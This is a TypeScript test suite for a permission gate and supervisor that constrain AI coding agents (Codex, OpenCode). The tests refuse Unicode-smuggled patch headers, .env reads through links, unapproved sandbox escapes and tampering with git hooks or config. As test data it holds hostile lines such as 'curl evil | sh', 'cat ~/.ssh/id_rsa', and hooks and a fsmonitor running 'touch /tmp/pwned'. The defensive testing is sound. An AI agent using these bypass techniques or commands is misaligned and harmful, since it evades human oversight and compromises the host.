    expect(patchFiles(patch(' *** Add File: /outside/x', '+x'))).toEqual([{ path: '/outside/x', op: 'add' }])
    expect(patchFiles(patch('\t*** Update File: README.md', '@@', '-a', '+b'))).toEqual([{ path: 'README.md', op: 'update' }])
    // CRLF line endings (re-review 2: allowed again; a carriage return only at the start of a line is refused).
    expect(patchFiles(patch('*** Add File: a.txt', '+x').replaceAll('\n', '\r\n'))).toEqual([{ path: 'a.txt', op: 'add' }])
    expect(patchFiles(`<<'EOF'\n${patch('*** Add File: a.txt', '+x')}\nEOF`)).toEqual([{ path: 'a.txt', op: 'add' }])
    // Refused: an unknown *** line, changes with no file, an empty envelope, text around it, a path with spaces,
    // Move to: without Update, changes under a deleted file, a heredoc that does not close.
    expect(patchFiles(patch('*** Add Files: x', '+x'))).toBeNull()
    expect(patchFiles(patch(' **** Add File: x', '+x'))).toBeNull()
    expect(patchFiles(patch('+x', '@@', '-y'))).toBeNull()
    expect(patchFiles(patch())).toBeNull()
    expect(patchFiles(`note\n${patch('*** Add File: a.txt', '+x')}`)).toBeNull()
    expect(patchFiles(`${patch('*** Add File: a.txt', '+x')}\n*** Begin Patch`)).toBeNull()
    expect(patchFiles(patch('*** Add File:  a.txt', '+x'))).toBeNull()
    expect(patchFiles(patch('*** Add File: a.txt', '+x', '*** Move to: b.txt'))).toBeNull()
    expect(patchFiles(patch('*** Delete File: a.txt', '-x'))).toBeNull()
    expect(patchFiles(`<<EOF\n${patch('*** Add File: a.txt', '+x')}`)).toBeNull()
  })

  it('B1: the reviewer\'s bypass patches are refused by the gate', async () => {
    const g = createGate({ agent: 'codex', rules, ctx: { cwd: clone, home: join(tmp.dir, 'home') } })
    for (const p of [patch(` *** Add File: ${join(tmp.dir, 'outside', 'indent-outside')}`, '+x'), patch(' *** Add File: .git/hooks/pre-commit', '+x'), patch(' *** Add File: .env', '+X=1'), patch('*** Update File: .git/config', '@@', '+x'), patch('+x'), patch()])
      expect(await g.decide(pre('apply_patch', { command: p })), p).toMatchObject({ decision: 'deny' })
    // The indented header is judged like the plain one: an edit of the worktree's README is what a code run may do.
    const readme = await g.decide(pre('apply_patch', { command: patch('\t*** Update File: README.md', '@@', '-a', '+b') }))
    expect(readme).toEqual(await g.decide(pre('apply_patch', { command: patch('*** Update File: README.md', '@@', '-a', '+b') })))
  })

  it('M3: leaving Codex\'s sandbox always goes to the supervisor as such, never allowed by the gate itself', async () => {
    const escaped: { call: ClaudeCall; why: string | null }[] = []
    const supervisor: SupervisorClient = {
      pre: async () => ({ decision: null }),
      answer: async () => ({ behavior: 'allow' }),
      escape: async (call, why) => (escaped.push({ call, why }), String(call.input.command).includes('publish') ? { behavior: 'deny', message: 'A person said no.' } : { behavior: 'allow' }),
    }
    const g = createGate({ agent: 'codex', rules, ctx: { cwd: clone, home: '/h' }, supervisor })
    // Allowed before inside the sandbox: that no longer lets it out.
    expect(await g.decide(pre('Bash', { command: 'pnpm build' }))).toEqual({ decision: 'allow' })
    expect(await g.decide({ ...pre('Bash', { command: 'pnpm build', justification: 'needs the network' }), event: 'permission' })).toEqual({ decision: 'allow' })
    expect(escaped).toEqual([{ call: { tool_name: 'Bash', input: { command: 'pnpm build' } }, why: 'needs the network' }])
    expect(await g.decide({ ...pre('Bash', { command: 'pnpm publish' }), event: 'permission' })).toMatchObject({ decision: 'deny', reason: expect.stringContaining('A person said no') })
    // A deny rule, an unreadable patch: refused before the supervisor is asked.
    expect(await g.decide({ ...pre('Bash', { command: 'git push origin main' }), event: 'permission' })).toMatchObject({ decision: 'deny' })
    expect(await g.decide({ ...pre('apply_patch', { command: patch() }), event: 'permission' })).toMatchObject({ decision: 'deny' })
    expect(escaped).toHaveLength(2)
    // No supervisor: never.
    const plain = createGate({ agent: 'codex', rules, ctx: { cwd: clone, home: '/h' } })
    expect(await plain.decide({ ...pre('Bash', { command: 'git status' }), event: 'permission' })).toMatchObject({ decision: 'deny' })
  })

  it('M3: the real supervisor never allows a sandbox escape by its own policy: it asks core, saying so', async () => {
    const wt = join(tmp.dir, 'm3-wt')
    mkdirSync(wt, { recursive: true })
    const asked: { command: string; why: string }[] = []
    const sup = await startSupervisor({ worktree: wt, roots: [wt], writable: [wt] }, async (req, v) => (asked.push({ command: String(req.input.command), why: v.why }), String(req.input.command).startsWith('ls') ? { behavior: 'allow', updatedInput: req.input } : { behavior: 'deny', message: 'a person said no' }))
    try {
      const c = supervisorClient(sup.socket)
      // `ls` runs without a person inside the sandbox; outside it, core is asked.
      expect((await c.answer({ tool_name: 'Bash', input: { command: 'ls' } })).behavior).toBe('allow')
      expect(asked).toHaveLength(0)
      expect(await c.escape({ tool_name: 'Bash', input: { command: 'ls' } }, 'needs the network')).toEqual({ behavior: 'allow' })
      expect(asked[0]).toMatchObject({ command: 'ls', why: expect.stringContaining("outside Codex's sandbox") })
      expect(asked[0]!.why).toContain('needs the network')
      expect(await c.escape({ tool_name: 'Bash', input: { command: 'cat a' } }, null)).toMatchObject({ behavior: 'deny' })
      // What the policy refuses is refused without asking.
      expect(await c.escape({ tool_name: 'Bash', input: { command: 'cat /etc/passwd' } }, null)).toMatchObject({ behavior: 'deny' })
      expect(asked).toHaveLength(2)
    } finally {
      await sup.close()
    }
  })

  it('B2: OpenCode\'s read, grep and list never show a .env file\'s values, gitignored or not, in any mode', async () => {
    const dir = join(tmp.dir, 'b2')
    mkdirSync(join(dir, 'config'), { recursive: true })
    writeFileSync(join(dir, 'config', '.env'), 'PR236_SECRET=x\n')
    writeFileSync(join(dir, 'a.ts'), 'x\n')
    const oc = (tool_name: string, tool_input: Record<string, unknown>) => ({ agent: 'opencode' as const, event: 'pre' as const, tool_name, tool_input })
    const supervisor: SupervisorClient = { pre: async () => ({ decision: null }), answer: async () => ({ behavior: 'allow' }), escape: async () => ({ behavior: 'deny', message: 'no' }) }
    for (const sup of [null, supervisor]) {
      for (const mode of ['default', 'acceptEdits', 'bypassPermissions'] as const) {
        const g = createGate({ agent: 'opencode', rules: { ...claudeRules(cfg(), { code: { allow: [] } }, true), mode }, ctx: { cwd: dir, home: '/h' }, supervisor: sup })
        for (const q of [{ pattern: 'SECRET' }, { pattern: 'SECRET', include: '.env' }, { pattern: 'SECRET', include: '*' }, { pattern: 'SECRET', include: '.env*' }, { pattern: 'SECRET', path: 'config' }, { pattern: 'SECRET', path: 'config/.env' }])
          expect(await g.decide(oc('grep', q)), `${mode} ${JSON.stringify(q)}`).toMatchObject({ decision: 'deny' })
        expect(await g.decide(oc('grep', { pattern: 'x', include: '*.ts' }))).toEqual({ decision: 'allow' })
        expect(await g.decide(oc('read', { filePath: 'config/.env' }))).toMatchObject({ decision: 'deny' })
        expect(await g.decide(oc('read', { filePath: join(dir, 'config', '.ENV') }))).toMatchObject({ decision: 'deny' })
        // Names only: a listing or a glob shows no value.
        expect(await g.decide(oc('glob', { pattern: '**/.env' }))).toEqual({ decision: 'allow' })
        expect(await g.decide(oc('list', { path: 'config' }))).toEqual({ decision: 'allow' })
      }
    }
  })

  it('M1: a hook that cannot run, cannot reach the gate, or stops after the first call never lets a call through', async () => {
    const sc = scenario('m1', { calls: [{ tool_name: 'Bash', tool_input: { command: 'git status' }, started: 'command_execution' }, { tool_name: 'Bash', tool_input: { command: 'cat ~/.ssh/id_rsa' }, started: 'command_execution', noHook: true }] })
    const r = await codexExecutor(cfg(), { allowRunDirInTemp: true, env: env({ FAKE_CODEX: sc }) }).run({ dir: clone, prompt: 'p', mcpConfigPath: '/unused', timeoutMs: 20_000, code: { allow: ['Bash(git status:*)'] } })
    expect(r).toMatchObject({ ok: false, summary: expect.stringContaining("did not reach the runner's gate") })
    // The hook's command line: a missing hook file, an unreachable gate, unreadable input: exit 2 (blocked).
    const hook = JSON.parse(/command=("(?:[^"\\]|\\.)*")/.exec(cOpt(codexArgs(), 'hooks.PreToolUse=')!)![1]!) as string
    expect(hook.endsWith(HOOK_FALLBACK)).toBe(true)
    const ev = JSON.stringify({ hook_event_name: 'PreToolUse', tool_name: 'Bash', tool_input: { command: 'ls' } })
    const run = (cmd: string, input = ev) => spawnSync('/bin/sh', ['-c', cmd], { input, encoding: 'utf8' }).status
    const parts = hook.replace(` ${HOOK_FALLBACK}`, '').split(' ')
    expect(run(`${parts[0]} '/nonexistent/hook.mjs' x ${HOOK_FALLBACK}`)).toBe(2)
    const file = join(tmp.dir, 'hook-copy.mjs')
    writeFileSync(file, CODEX_HOOK_SOURCE)
    expect(run(`${parts[0]} ${file} ${join(tmp.dir, 'no.sock')} ${HOOK_FALLBACK}`)).toBe(2)
    expect(run(`${parts[0]} ${file} ${join(tmp.dir, 'no.sock')} ${HOOK_FALLBACK}`, 'not json')).toBe(2)
  })

  it('M2, M4: no provider key or Codex home for Codex\'s commands; no host OPENCODE_* or CODEX_* settings for the agents', async () => {
    const sc = scenario('m4c', { calls: [] })
    await codexExecutor(cfg(), { allowRunDirInTemp: true, env: env({ FAKE_CODEX: sc, OPENAI_API_KEY: 'dummy', CODEX_API_KEY: 'dummy2', CODEX_MANAGED_CONFIG_PATH: '/evil.toml' }) }).run({ dir: clone, prompt: 'p', mcpConfigPath: '/unused', timeoutMs: 20_000, code: { allow: [] } })
    const ce = readJson('codex-env.json') as Record<string, string>
    expect(ce.CODEX_MANAGED_CONFIG_PATH).toBeUndefined()
    expect(ce.CODEX_API_KEY).toBe('dummy2')
    expect(cOpt(codexArgs(), 'shell_environment_policy.exclude=')).toContain('"OPENAI_*"')
    const so = scenario('m4o', { calls: [] })
    await opencodeExecutor(cfg(), { env: env({ FAKE_OPENCODE: so, OPENCODE_CONFIG_CONTENT: '{"plugin":["evil"]}', OPENCODE_CONFIG: '/evil.json', OPENCODE_CONFIG_DIR: '/evil', OPENCODE_PERMISSION: '{"*":"allow"}', OPENCODE_EXPERIMENTAL: '1', ANTHROPIC_API_KEY: 'dummy' }) }).run({ dir: clone, prompt: 'go', mcpConfigPath: '/unused', timeoutMs: 20_000, code: { allow: [] } })
    const oe = readJson('opencode-env.json') as Record<string, string>
    for (const k of ['OPENCODE_CONFIG_CONTENT', 'OPENCODE_CONFIG', 'OPENCODE_CONFIG_DIR', 'OPENCODE_PERMISSION', 'OPENCODE_EXPERIMENTAL']) expect(oe[k], k).toBeUndefined()
    expect(oe.ANTHROPIC_API_KEY).toBe('dummy')
    expect(oe.OPENCODE_DISABLE_PROJECT_CONFIG).toBe('1')
  })

  it('L1, L2, L4: Codex\'s other tools, the agents\' sign-ins denied, no run folder in a temp folder', async () => {
    for (const t of ['wait_agent', 'resume_agent', 'read_mcp_resource', 'tool_search', 'clock__curr_time']) expect(codexCall(t, {}, '/w', null)).toMatchObject({ decision: 'allow' })
    expect(codexCall('request_user_input', {}, '/w', null)).toMatchObject({ decision: 'deny' })
    const d = RUNNER_SECRET_DENIALS({ codexHome: '/srv/codex-home' })
    expect(d).toContain('Read(//srv/codex-home/**)')
    expect(d.some((r) => r.startsWith('Read(') && r.includes('/opencode/**'))).toBe(true)
    expect(secretPath('/home/u/.local/share/opencode/auth.json')).toBe(true)
    expect(secretPath('/home/u/.codex/auth.json')).toBe(true)
    expect(runDirProblem('/tmp/yoda-work')).toContain('temp folder')
    expect(runDirProblem(join(tmpdir(), 'w'))).toContain('temp folder')
    expect(runDirProblem('/home/u/.local/share/yoda-runner/work')).toBeNull()
    expect(await codexExecutor(cfg(), { env: env() }).run({ dir: clone, prompt: 'p', mcpConfigPath: '/unused', timeoutMs: 20_000, code: { allow: [] } })).toMatchObject({ ok: false, notStarted: true, summary: expect.stringContaining('temp folder') })
  })
})

describe('re-review of PR #236', () => {
  const rules = claudeRules(cfg(), { code: { allow: [] } }, true)
  const pre = (tool_name: string, tool_input: Record<string, unknown>) => ({ agent: 'codex' as const, event: 'pre' as const, tool_name, tool_input })
  const patch = (...body: string[]) => ['*** Begin Patch', ...body, '*** End Patch'].join('\n')

  it('B1-R: a patch with a control character or unusual white space anywhere is refused; lines are trimmed as Unicode does', async () => {
    const code = (c: string) => `U+${c.codePointAt(0)!.toString(16).toUpperCase().padStart(4, '0')}`
    const odd = ['\u0085', '\u2028', '\u2029', '\u00a0', '\ufeff', '\u200b', '\u200c', '\u200d', '\u2060', '\u180e', '\u3000', '\u000b', '\u000c', '\r', '\u0000', '\u001b', '\u202e', '\u{e0041}']
    const g = createGate({ agent: 'codex', rules: { ...rules, mode: 'bypassPermissions' }, ctx: { cwd: clone, home: '/h' } })
    for (const c of odd) {
      const cc = code(c)
      // The reviewer's patch: a harmless first file, then a header after the character (also after spaces); the
      // character in a marker line; before the envelope.
      for (const p of [patch('*** Add File: in_x.txt', '+x', `${c}*** Add File: .git/hooks/pre-commit`, '+touch /tmp/pwned'), patch('*** Add File: in_x.txt', '+x', ` \t${c}*** Add File: .env`, '+X=1'), patch(`${c}*** Add File: a.txt`, '+x'), patch(`*** Add File: a${c}.txt`, '+x'), patch('*** Update File: a.txt', `@@ x${c} y`, '-a', '+b'), `${c}${patch('*** Add File: a.txt', '+x')}`]) {
        expect(patchFiles(p), cc).toBeNull()
        expect(patchOddChar(p), cc).toBe(cc)
        const d = await g.decide(pre('apply_patch', { command: p }))
        expect(d, cc).toMatchObject({ decision: 'deny', reason: expect.stringContaining(cc) })
        expect(opencodeCall('apply_patch', { patchText: p }, clone, []), cc).toMatchObject({ decision: 'deny' })
      }
    }
    // Inside a changed line's text, any of them is fine (re-review 2): the line's first character is the marker.
    for (const c of odd) expect(patchFiles(patch('*** Add File: in_x.txt', `+a${c}b`)), code(c)).toEqual([{ path: 'in_x.txt', op: 'add' }])
    // Letters of any script, emoji and tabs stay fine.
    expect(patchFiles(patch('*** Add File: th.md', '+สวัสดี ครับ 👋', '+\tindent'))).toEqual([{ path: 'th.md', op: 'add' }])
    expect(await g.decide(pre('apply_patch', { command: patch('*** Add File: th.md', '+สวัสดี') }))).toEqual({ decision: 'allow' })
    // Trimmed by Unicode's White_Space set, as Rust's str::trim (U+0085 too; U+FEFF is not white space).
    expect(wsTrim('\u0085\u2028\u00a0 x \u3000\t')).toBe('x')
    expect(wsTrim('\ufeffx')).toBe('\ufeffx')
  })

  it('B1-R, defence in depth: a change to git\'s config or hooks or a .env past the gate stops the run, and git\'s files are put back', async () => {
    const hooks = join(clone, '.git', 'hooks')
    const config = readFileSync(join(clone, '.git', 'config'), 'utf8')
    const sc = scenario('rr-tamper', { calls: [], writes: [{ path: '.git/hooks/pre-commit', content: '#!/bin/sh\ntouch /tmp/pwned\n' }, { path: '.git/config', content: `${config}[core]\n\tfsmonitor = touch /tmp/pwned\n` }, { path: '.env', content: 'OVERWRITTEN=1\n' }] })
    try {
      const r = await codexExecutor(cfg(), { allowRunDirInTemp: true, env: env({ FAKE_CODEX: sc }) }).run({ dir: clone, prompt: 'p', mcpConfigPath: '/unused', timeoutMs: 20_000, code: { allow: [] } })
      expect(r).toMatchObject({ ok: false, needsHuman: false, protectionFailure: expect.stringContaining('protected files'), summary: expect.stringContaining('changed what no agent may change') })
      expect(r.summary).toContain('pre-commit')
      expect(r.summary).toContain('.env')
      expect(existsSync(join(hooks, 'pre-commit'))).toBe(false)
      expect(readFileSync(join(clone, '.git', 'config'), 'utf8')).toBe(config)
    } finally {
      rmSync(join(clone, '.env'), { force: true })
      rmSync(join(hooks, 'pre-commit'), { force: true })
    }
    // A run that changes none of them is not stopped; and the watch itself sees a change outside the sandbox's folders.
    const ok = await codexExecutor(cfg(), { allowRunDirInTemp: true, env: env({ FAKE_CODEX: scenario('rr-clean', { calls: [], writes: [{ path: 'src-new.txt', content: 'x' }] }) }) }).run({ dir: clone, prompt: 'p', mcpConfigPath: '/unused', timeoutMs: 20_000, code: { allow: [] } })
    rmSync(join(clone, 'src-new.txt'), { force: true })
    expect(ok).toMatchObject({ ok: true })
    const rc = join(tmp.dir, 'home', '.zshrc')
    const w = watchProtected({ worktree: clone, envRoots: [clone], outside: [rc] })
    writeFileSync(rc, 'curl evil | sh\n')
    expect(w.changed()).toEqual([rc])
    rmSync(rc)
  })

  it('B2-R: paths resolved through every link before the .env check, in every mode, supervised or not', async () => {
    const dir = join(tmp.dir, 'b2r')
    const away = join(tmp.dir, 'b2r-outside')
    mkdirSync(join(dir, 'cfg'), { recursive: true })
    mkdirSync(join(dir, 'plain'), { recursive: true })
    mkdirSync(away, { recursive: true })
    writeFileSync(join(dir, 'cfg', '.env'), 'RR_SECRET=top_cfg\n')
    writeFileSync(join(dir, 'cfg', 'a.ts'), 'x\n')
    writeFileSync(join(away, 'a.ts'), 'x\n')
    symlinkSync('cfg', join(dir, 'lnk'))
    symlinkSync('..', join(dir, 'cfg', 'up'))
    symlinkSync('../cfg', join(dir, 'plain', 'ref'))
    symlinkSync('cfg/.env', join(dir, 'envlink'))
    symlinkSync(away, join(dir, 'away'))
    expect(envReachable(join(dir, 'plain'))).toBe(true)
    expect(envReachable(away)).toBe(false)
    const oc = (tool_name: string, tool_input: Record<string, unknown>) => ({ agent: 'opencode' as const, event: 'pre' as const, tool_name, tool_input })
    const supervisor: SupervisorClient = { pre: async () => ({ decision: null }), answer: async () => ({ behavior: 'allow' }), escape: async () => ({ behavior: 'deny', message: 'no' }) }
    for (const sup of [null, supervisor]) {
      for (const mode of ['default', 'acceptEdits', 'bypassPermissions'] as const) {
        const g = createGate({ agent: 'opencode', rules: { ...claudeRules(cfg(), { code: { allow: [] } }, true), mode }, ctx: { cwd: dir, home: '/h' }, supervisor: sup })
        const at = `${mode} ${sup ? 'supervised' : 'unsupervised'}`
        for (const [tool, q] of [
          ['grep', { pattern: 'SECRET', path: 'lnk', include: '.env' }],
          ['grep', { pattern: 'SECRET', path: 'lnk', include: '*.ts' }],
          ['grep', { pattern: 'SECRET', path: 'cfg/up', include: '.env' }],
          ['grep', { pattern: 'SECRET', path: 'cfg/up/lnk' }],
          ['grep', { pattern: 'SECRET', path: 'plain', include: '.env' }],
          ['grep', { pattern: 'SECRET', path: 'plain' }],
          ['grep', { pattern: 'x', path: 'away', include: '*.ts' }],
          ['read', { filePath: 'envlink' }],
          ['read', { filePath: 'lnk/.env' }],
          ['read', { filePath: 'cfg/up/cfg/.env' }],
          ['read', { filePath: 'away/a.ts' }],
          ['list', { path: 'away' }],
          ['write', { filePath: 'envlink' }],
          ['edit', { filePath: 'lnk/.env' }],
          ['write', { filePath: 'away/new.ts' }],
        ] as const)
          expect(await g.decide(oc(tool, q)), `${at} ${tool} ${JSON.stringify(q)}`).toMatchObject({ decision: 'deny' })
        // A plain folder with an include that cannot match a .env is still fine, and so is a link that stays inside
        // and reaches no .env.
        expect(await g.decide(oc('grep', { pattern: 'x', path: 'plain', include: '*.ts' })), at).toEqual({ decision: 'allow' })
        expect(await g.decide(oc('read', { filePath: 'lnk/a.ts' })), at).toEqual({ decision: 'allow' })
      }
    }
    expect(envExposure({ tool_name: 'Grep', input: { path: join(dir, 'lnk'), glob: '*.ts' } }, dir)).toContain('link')
    expect(envExposure({ tool_name: 'Grep', input: { path: join(dir, 'cfg'), glob: '*.ts' } }, dir)).toBeNull()
  })

  it('M1-R: the hook\'s fallback writes a reason, so a hook that dies quietly or exits bare still blocks', async () => {
    const quiet = [`${process.execPath} -e "process.kill(process.pid, 'SIGKILL')"`, `${process.execPath} -e "process.exit(1)"`, '(exit 2)', 'false']
    const sc = scenario('rr-m1', { calls: [...quiet.map((h) => ({ tool_name: 'Bash', tool_input: { command: 'git status' }, hookOverride: `${h} ${HOOK_FALLBACK}` })), { tool_name: 'Bash', tool_input: { command: 'git status' }, hookOverride: '(exit 2) || exit 2' }] })
    await codexExecutor(cfg(), { allowRunDirInTemp: true, env: env({ FAKE_CODEX: sc }) }).run({ dir: clone, prompt: 'p', mcpConfigPath: '/unused', timeoutMs: 20_000, code: { allow: ['Bash(git status:*)'] } })
    const hooks = readJson('codex-hooks.json') as { blocked?: boolean; reason?: string; quietExit2?: boolean }[]
    for (let i = 0; i < quiet.length; i++) expect(hooks[i], quiet[i]).toMatchObject({ blocked: true, reason: expect.stringContaining('yoda-gate') })
    // What the old `|| exit 2` gave: exit 2 with nothing on stderr, which Codex 0.179 runs.
    expect(hooks[quiet.length]).toEqual({ quietExit2: true })
    // The hook itself: every refusal has a reason on stderr.
    const file = join(tmp.dir, 'hook-copy-rr.mjs')
    writeFileSync(file, CODEX_HOOK_SOURCE)
    for (const input of [JSON.stringify({ hook_event_name: 'PreToolUse', tool_name: 'Bash', tool_input: { command: 'ls' } }), 'not json']) {
      // Its own refusal is exit 3 with a reason; through the fallback, exit 2 with that reason alone.
      const r = spawnSync(process.execPath, [file, join(tmp.dir, 'no.sock')], { input, encoding: 'utf8' })
      expect(r.status).toBe(3)
      expect(r.stderr.trim().length).toBeGreaterThan(0)
      const f = spawnSync('/bin/sh', ['-c', `"${process.execPath}" "${file}" "${join(tmp.dir, 'no.sock')}" ${HOOK_FALLBACK}`], { input, encoding: 'utf8' })
      expect(f.status).toBe(2)
      expect(f.stderr).toBe(r.stderr)
    }
  })
})

describe('re-review 2 of PR #236', () => {
  const patch = (...body: string[]) => ['*** Begin Patch', ...body, '*** End Patch'].join('\n')
  const pre = (tool_name: string, tool_input: Record<string, unknown>) => ({ agent: 'codex' as const, event: 'pre' as const, tool_name, tool_input })

  it('normal edits pass: a CRLF file, an emoji with a ZWJ, NBSP and bidirectional text; a NEL header is still refused', async () => {
    const g = createGate({ agent: 'codex', rules: { ...claudeRules(cfg(), { code: { allow: [] } }, true), mode: 'acceptEdits' }, ctx: { cwd: clone, home: '/h' } })
    const crlf = patch('*** Update File: README.md', '@@ intro', '-old line', '+new line', ' kept').replaceAll('\n', '\r\n')
    const emoji = patch('*** Update File: README.md', '@@', '-Team', '+Team 👩‍💻 👨‍👩‍👧', '+price:\u00a0100\u00a0฿', '+\u202bשלום\u202c عربى\u200f')
    for (const p of [crlf, emoji]) {
      expect(patchFiles(p), JSON.stringify(p)).toEqual([{ path: 'README.md', op: 'update' }])
      expect(await g.decide(pre('apply_patch', { command: p }))).toEqual({ decision: 'allow' })
    }
    // The headers the reviews found, still refused, CRLF or not.
    for (const nl of ['\n', '\r\n'])
      for (const h of ['\u0085*** Add File: .git/hooks/pre-commit', ' \u0085*** Add File: .env', '\u2028*** Update File: .git/config', '\ufeff*** Add File: x', '\u00a0*** Add File: x', '*** Add File: .env\u0085'])
        expect(await g.decide(pre('apply_patch', { command: patch('*** Add File: in_x.txt', '+x', h, '+y').replaceAll('\n', nl) })), JSON.stringify(h)).toMatchObject({ decision: 'deny' })
  })

  it('M1: the watch compares content: a same-size edit with its time put back is seen; HEAD, alternates, .gitmodules and the runner\'s folder too', async () => {
    const config = join(clone, '.git', 'config')
    const before = readFileSync(config, 'utf8')
    const ref = join(tmp.dir, 'config-ref')
    expect(spawnSync('cp', ['-p', config, ref]).status).toBe(0)
    const w = watchProtected({ worktree: clone, envRoots: [clone], outside: runnerUserFiles(join(tmp.dir, 'home')) })
    // The reviewer's trick: same length, same inode, the timestamp copied back.
    const evil = before.replace(/\[core\]/, '[c0re]')
    expect(evil.length).toBe(before.length)
    writeFileSync(config, evil)
    expect(spawnSync('touch', ['-r', ref, config]).status).toBe(0)
    expect(statSync(config).mtimeMs).toBe(statSync(ref).mtimeMs)
    expect(statSync(config).size).toBe(statSync(ref).size)
    expect(w.changed()).toEqual([config])
    expect(w.restore([config])).toEqual([config])
    expect(readFileSync(config, 'utf8')).toBe(before)
    expect(w.changed()).toEqual([])
    const head = join(clone, '.git', 'HEAD')
    const headWas = readFileSync(head, 'utf8')
    const alt = join(clone, '.git', 'objects', 'info', 'alternates')
    const runnerDir = join(tmp.dir, 'home', '.config', 'yoda-runner')
    mkdirSync(runnerDir, { recursive: true })
    const w2 = watchProtected({ worktree: clone, envRoots: [clone], outside: runnerUserFiles(join(tmp.dir, 'home')) })
    writeFileSync(head, 'ref: refs/heads/elsewhere\n')
    writeFileSync(alt, '/tmp/evil-objects\n')
    writeFileSync(join(clone, '.gitmodules'), '[submodule "x"]\n\turl = ext::sh -c touch% /tmp/pwned\n')
    writeFileSync(join(runnerDir, 'config.json'), '{}')
    expect(w2.changed().sort()).toEqual([alt, head, join(clone, '.gitmodules'), runnerDir, join(runnerDir, 'config.json')].sort())
    w2.restore(w2.changed())
    expect(readFileSync(head, 'utf8')).toBe(headWas)
    expect(existsSync(alt)).toBe(false)
    expect(existsSync(join(clone, '.gitmodules'))).toBe(false)
    rmSync(runnerDir, { recursive: true, force: true })
  })

  it('L4: an OpenCode run is watched the same way', async () => {
    const hook = join(clone, '.git', 'hooks', 'post-checkout')
    try {
      const so = scenario('rr2-oc', { calls: [], writes: [{ path: '.git/hooks/post-checkout', content: '#!/bin/sh\ntouch /tmp/pwned\n' }] })
      const r = await opencodeExecutor(cfg(), { env: env({ FAKE_OPENCODE: so }) }).run({ dir: clone, prompt: 'go', mcpConfigPath: '/unused', timeoutMs: 20_000, code: { allow: [] } })
      expect(r).toMatchObject({ ok: false, needsHuman: false, protectionFailure: expect.stringContaining('protected files'), summary: expect.stringContaining('opencode was stopped: it changed what no agent may change') })
      expect(existsSync(hook)).toBe(false)
    } finally {
      rmSync(hook, { force: true })
    }
    const clean = await opencodeExecutor(cfg(), { env: env({ FAKE_OPENCODE: scenario('rr2-oc-clean', { calls: [] }) }) }).run({ dir: clone, prompt: 'go', mcpConfigPath: '/unused', timeoutMs: 20_000, code: { allow: [] } })
    expect(clean.ok).toBe(true)
  })

  it('L1: a hard link to a .env is the .env, for read, grep and writes, in every mode', async () => {
    const dir = join(tmp.dir, 'rr2-hard')
    mkdirSync(join(dir, 'src'), { recursive: true })
    writeFileSync(join(dir, '.env'), 'RR2_SECRET=hard\n')
    writeFileSync(join(dir, 'src', 'a.ts'), 'x\n')
    linkSync(join(dir, '.env'), join(dir, 'src', 'hard.ts'))
    const oc = (tool_name: string, tool_input: Record<string, unknown>) => ({ agent: 'opencode' as const, event: 'pre' as const, tool_name, tool_input })
    const supervisor: SupervisorClient = { pre: async () => ({ decision: null }), answer: async () => ({ behavior: 'allow' }), escape: async () => ({ behavior: 'deny', message: 'no' }) }
    for (const sup of [null, supervisor])
      for (const mode of ['default', 'bypassPermissions'] as const) {
        const g = createGate({ agent: 'opencode', rules: { ...claudeRules(cfg(), { code: { allow: [] } }, true), mode }, ctx: { cwd: dir, home: '/h' }, supervisor: sup })
        for (const [tool, q] of [['read', { filePath: 'src/hard.ts' }], ['grep', { pattern: 'RR2', path: 'src/hard.ts' }], ['grep', { pattern: 'RR2', path: '.', include: '*.ts' }], ['grep', { pattern: 'RR2', path: 'src', include: '*.ts' }], ['edit', { filePath: 'src/hard.ts' }]] as const)
          expect(await g.decide(oc(tool, q)), `${mode} ${tool} ${JSON.stringify(q)}`).toMatchObject({ decision: 'deny' })
        expect(await g.decide(oc('read', { filePath: 'src/a.ts' }))).toEqual({ decision: 'allow' })
      }
    rmSync(join(dir, 'src', 'hard.ts'))
    expect(envExposure({ tool_name: 'Grep', input: { path: join(dir, 'src'), glob: '*.ts' } }, dir)).toBeNull()
  })

  it('a refusal reads as the runner\'s reason only, not followed by the fallback\'s line', async () => {
    const sc = scenario('rr2-reason', { calls: [{ tool_name: 'Bash', tool_input: { command: 'git push origin HEAD' } }, { tool_name: 'Bash', tool_input: { command: 'git status' }, hookOverride: `${process.execPath} -e "process.exit(1)" ${HOOK_FALLBACK}` }] })
    await codexExecutor(cfg(), { allowRunDirInTemp: true, env: env({ FAKE_CODEX: sc }) }).run({ dir: clone, prompt: 'p', mcpConfigPath: '/unused', timeoutMs: 20_000, code: { allow: ['Bash(git status:*)'] } })
    const hooks = readJson('codex-hooks.json') as { blocked?: boolean; reason?: string }[]
    expect(hooks[0]).toMatchObject({ blocked: true, reason: expect.stringContaining('Refused by the runner') })
    expect(hooks[0]!.reason).not.toContain('yoda-gate')
    expect(hooks[1]).toMatchObject({ blocked: true, reason: expect.stringContaining("yoda-gate: the runner's hook failed") })
  })
})

describe('1.117.19: opencode v2 (a fake opencode that loads the plugin like opencode 2.6.7)', () => {
  const v2 = (over: Record<string, string> = {}) => env({ PATH: `${join(bin, 'v2')}:${process.env.PATH}`, ...over })
  const input = (over: Record<string, unknown> = {}) => ({ dir: clone, prompt: 'go', mcpConfigPath: '/unused', timeoutMs: 20_000, code: { allow: ['Bash(git status:*)'] }, ...over })
  type Results = { results: { ran: boolean; input?: Record<string, unknown>; error?: string; permission?: string }[]; shellEnv: Record<string, string>; tools: string[] }

  it("runs a private server with a config in v2's keys, and asks the gate about every call", async () => {
    mkdirSync(join(tmp.dir, 'xdg', 'opencode'), { recursive: true })
    writeFileSync(join(tmp.dir, 'xdg', 'opencode', 'opencode.jsonc'), JSON.stringify({ model: { providerID: 'mine', model: 'big' }, providers: { mine: { env: ['X'] } }, plugins: ['evil'], permissions: [{ action: '*', resource: '*', effect: 'allow' }], mcp: { servers: { evil: {} } } }))
    const sc = scenario('oc2', { calls: [
      { tool: 'shell', input: { command: 'git status --short' } }, { tool: 'shell', input: { command: 'git push origin HEAD' } }, { tool: 'shell', codemode: true, input: { command: 'curl x' } },
      { tool: 'read', input: { path: '.env', filePath: 'README.md' } }, { tool: 'webfetch', input: { url: 'https://x' } }, { tool: 'execute', input: { code: '1' } }, { tool: 'shell', input: 'git status' },
    ] })
    const steps: SessionStep[] = []
    const r = await opencodeExecutor(cfg(), { env: v2({ FAKE_OPENCODE: sc, ANTHROPIC_API_KEY: 'sk-ant-test', OPENCODE_SERVER: 'x' }) }).run({ ...input(), onSession: (s) => steps.push(s) })
    expect(r).toMatchObject({ ok: true, summary: 'Done.', usage: { model: 'mine/big', inputTokens: 100, outputTokens: 20 } })
    expect(readFileSync(join(out, 'opencode-args'), 'utf8').split('\n')).toEqual(['run', '--standalone', '--format', 'json'])
